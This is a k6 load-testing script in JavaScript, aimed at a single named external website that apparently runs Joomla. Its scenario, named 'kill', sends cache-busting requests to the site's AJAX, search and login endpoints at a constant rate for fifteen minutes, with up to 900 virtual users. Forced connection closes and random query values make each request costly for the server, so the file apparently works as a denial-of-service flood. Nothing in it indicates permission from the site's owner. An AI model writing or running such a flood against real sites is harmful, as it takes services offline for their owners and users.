import http from 'k6/http';
const BASE = 'https://borlachschuleonline.de';
const rnd = n => Math.floor(Math.random() * n);
const close = { headers: { Connection: 'close' }, timeout: '20s', redirects: 0 };
export const options = {
discardResponseBodies: true,
scenarios: {
kill: {
executor: 'constant-arrival-rate',
rate: 15,
timeUnit: '1s',
duration: '15m',
preAllocatedVUs: 200,
maxVUs: 900,
},
},
};
export default function () {
const r = Math.random();
if (r < 0.5) http.get(BASE + '/index.php?option=com_ajax&format=json&x=' + Math.random(), close);
else if (r < 0.8) http.get(BASE + '/index.php?option=com_search&searchword=' + rnd(99999) + '&x=' + Math.random(), close);
else http.get(BASE + '/index.php?option=com_users&view=login&x=' + Math.random(), close);
}
